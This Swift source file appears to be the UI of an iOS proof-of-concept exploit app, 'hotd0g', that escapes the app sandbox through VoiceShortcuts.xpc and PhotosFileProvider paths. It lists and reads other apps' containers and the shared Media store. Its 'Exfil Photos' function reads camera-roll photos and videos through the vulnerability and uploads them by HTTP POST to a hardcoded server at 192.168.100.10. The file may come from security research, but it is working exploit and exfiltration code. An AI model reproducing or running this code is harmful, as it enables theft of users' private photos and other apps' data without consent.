//
//  ContentView.swift
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

import SwiftUI
import Photos

/// Server configuration for exfiltration
let SERVER_URL = "http://192.168.100.10:8888/upload"

/// Captures the shim's logger block into an observable string for the UI.
final class Console: ObservableObject {
    @Published var output = ""

    func start() {
        hd_set_logger { [weak self] line in
            let text = line ?? ""
            DispatchQueue.main.async { self?.append(text) }
        }
    }

    func append(_ line: String) {
        output += line + "\n"
    }
}

struct ContentView: View {
    @StateObject private var console = Console()
    @State private var path = "/private/var/mobile/Media"
    @State private var connected = false

    var body: some View {
        NavigationStack {
            Form {
                Section("Target Path") {
                    TextField("Target", text: $path)
                        .disableAutocorrection(true)
                        .textInputAutocapitalization(.never)
                }

                Section("Connect") {
                    Button("Connect to VoiceShortcuts.xpc") { connect() }
                }

                Section("Reach") {
                    // PhotosFileProvider traversal into the Containers tree — other apps' data.
                    Button("Reach app containers (other apps' data)") { reachContainers() }
                    // PhotosFileProvider traversal into the shared Media store.
                    Button("Reach via Photos (Media)") { reachPhotos() }
                        .disabled(path.isEmpty)
                    // LocalStorage fid=<inode> namespace (any path we can name an inode for).
                    Button("Reach via fid= (Library inode)") { reachFid() }
                        .disabled(path.isEmpty)
                }

                Section("Identity") {
                    Button("Show app identity (unentitled)") { showIdentity() }
                }

                Section("Exfil Photos") {
                    Button("Upload Photos to Server") { uploadPhotos() }
                }

                Section("Log") {
                    ScrollViewReader { proxy in
                        ScrollView {
                            Text(console.output)
                                .font(.system(.footnote, design: .monospaced))
                                .textSelection(.enabled)
                                .fixedSize(horizontal: false, vertical: true)
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .id("bottom")
                        }
                        .frame(height: 280)
                        .onChange(of: console.output) { _, _ in
                            withAnimation { proxy.scrollTo("bottom", anchor: .bottom) }
                        }
                    }
                    Button("Clear") { console.output = "" }
                }
            }
            .navigationTitle("hotd0g")
            .navigationBarTitleDisplayMode(.inline)
            .onAppear { console.start() }
        }
    }

    // MARK: - actions

    func connect() {
        let r = asDict(hd_connect())
        connected = r.bool("ok")
        console.append("connect: ok=\(connected) control=\(r["control"] ?? "?")")
    }

    func reachPhotos() {
        if !connected { connect() }
        report(route: "photos", grant: asDict(hd_photos_grant(path)), resolvedKey: "url")
    }

    func reachFid() {
        if !connected { connect() }
        report(route: "fid=", grant: asDict(hd_fid_grant(path)), resolvedKey: "resolved")
    }

    func reachContainers() {
        if !connected { connect() }
        report(route: "containers",
               grant: asDict(hd_photos_grant("/private/var/mobile/Containers/Data/Application")),
               resolvedKey: "url")
    }

    func showIdentity() {
        let r = asDict(hd_identity())
        console.append("identity: bundle=\(r["bundleID"] ?? "?") os=\(r["os"] ?? "?") build=\(r["build"] ?? "?") uid=\(r["uid"] ?? "?")")
    }

    func uploadPhotos() {
        if !connected { connect() }
        
        // 通过漏洞获取 Media 目录访问权限
        let grant = asDict(hd_photos_grant("/private/var/mobile/Media/DCIM"))
        guard grant.bool("ok") else {
            console.append("[upload] Failed to reach DCIM: \(grant["error"] ?? "unknown")")
            return
        }
        console.append("[upload] Got access to DCIM")
        
        // 列出 DCIM 下的文件夹
        let dcimPath = "/private/var/mobile/Media/DCIM"
        let dcimList = asDict(hd_list(dcimPath))
        let folders = dcimList["entries"] as? [[AnyHashable: Any]] ?? []
        
        console.append("[upload] Found \(folders.count) folders in DCIM")
        
        var uploadedCount = 0
        let maxUploads = 10 // 限制上传数量用于测试
        
        for folder in folders where folder.bool("isDir") {
            let folderName = folder.str("name")
            if !folderName.contains("APPLE") { continue }
            
            let folderPath = dcimPath + "/" + folderName
            let _ = asDict(hd_photos_grant(folderPath)) // 获取子文件夹权限
            
            let files = asDict(hd_list(folderPath))
            let entries = files["entries"] as? [[AnyHashable: Any]] ?? []
            
            for entry in entries where !entry.bool("isDir") {
                let fileName = entry.str("name")
                let filePath = folderPath + "/" + fileName
                
                // 只上传图片
                let ext = (fileName as NSString).pathExtension.lowercased()
                guard ["jpg", "jpeg", "png", "heic", "mov", "mp4"].contains(ext) else { continue }
                
                // 读取文件
                let readResult = asDict(hd_read(filePath, 0, 10 * 1024 * 1024)) // 最大10MB
                guard readResult.bool("ok"), let data = readResult["data"] as? Data else {
                    console.append("[upload] Failed to read \(fileName)")
                    continue
                }
                
                // 上传到服务器
                uploadFile(data: data, fileName: fileName)
                uploadedCount += 1
                console.append("[upload] Sent \(fileName) (\(data.count) bytes)")
                
                if uploadedCount >= maxUploads {
                    console.append("[upload] Reached max uploads limit (\(maxUploads))")
                    return
                }
            }
        }
        
        console.append("[upload] Done! Uploaded \(uploadedCount) files")
    }
    
    func uploadFile(data: Data, fileName: String) {
        guard let url = URL(string: SERVER_URL) else { return }
        
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        
        let boundary = UUID().uuidString
        request.setValue("multipart/form-data; boundary=\(boundary)", forHTTPHeaderField: "Content-Type")
        
        var body = Data()
        body.append("--\(boundary)\r\n".data(using: .utf8)!)
        body.append("Content-Disposition: form-data; name=\"file\"; filename=\"\(fileName)\"\r\n".data(using: .utf8)!)
        body.append("Content-Type: application/octet-stream\r\n\r\n".data(using: .utf8)!)
        body.append(data)
        body.append("\r\n--\(boundary)--\r\n".data(using: .utf8)!)
        
        request.httpBody = body
        
        URLSession.shared.dataTask(with: request) { _, response, error in
            DispatchQueue.main.async {
                if let error = error {
                    self.console.append("[upload] Error: \(error.localizedDescription)")
                } else if let http = response as? HTTPURLResponse {
                    self.console.append("[upload] Server responded: \(http.statusCode)")
                }
            }
        }.resume()
    }

    /// Prove the reach: resolve the path, then list it, read one file, and show the
    /// write capability via access(W_OK) / the issued token class — never a destructive write.
    private func report(route: String, grant: [AnyHashable: Any], resolvedKey: String) {
        let ok = grant.bool("ok")
        let resolved = grant.str(resolvedKey)
        let tokenClass = grant["tokenClass"] as? String ?? "none"
        console.append("[\(route)] ok=\(ok) resolved=\(resolved.isEmpty ? "?" : resolved) token=\(tokenClass)")
        guard ok, !resolved.isEmpty else {
            console.append("[\(route)] not reached: \(grant["error"] ?? grant["detail"] ?? "?")")
            return
        }

        // Write capability WITHOUT writing: access(W_OK) + the sandbox-extension token class.
        let writable = asDict(hd_status(resolved)).bool("writable")
        console.append("[\(route)] W_OK=\(writable) (token class '\(tokenClass)') — write capability proven, nothing written")

        // List the reached container and read the head of the first regular file.
        let entries = asDict(hd_list(resolved))["entries"] as? [[AnyHashable: Any]] ?? []
        console.append("[\(route)] listed \(entries.count) entries")
        for e in entries.prefix(8) {
            console.append("    \(e.bool("isDir") ? "d" : "-") \(e.str("name"))")
        }
        if let file = entries.first(where: { !$0.bool("isDir") }), !file.str("name").isEmpty {
            let name = file.str("name")
            let rd = asDict(hd_read(resolved + "/" + name, 0, 64))
            if rd.bool("ok"), let data = rd["data"] as? Data {
                console.append("[\(route)] read \(data.count) B from \(name): \(data.map { String(format: "%02x", $0) }.prefix(16).joined())")
            } else {
                console.append("[\(route)] read \(name) failed: errno=\(rd["errnoValue"] ?? "?")")
            }
        }
    }
}

/// Small helpers to read the shim's NSDictionary results without the repeated casting.
private func asDict(_ v: Any?) -> [AnyHashable: Any] { v as? [AnyHashable: Any] ?? [:] }

private extension Dictionary where Key == AnyHashable {
    func str(_ k: String) -> String { self[k] as? String ?? "" }
    func bool(_ k: String) -> Bool { self[k] as? Bool ?? false }
}
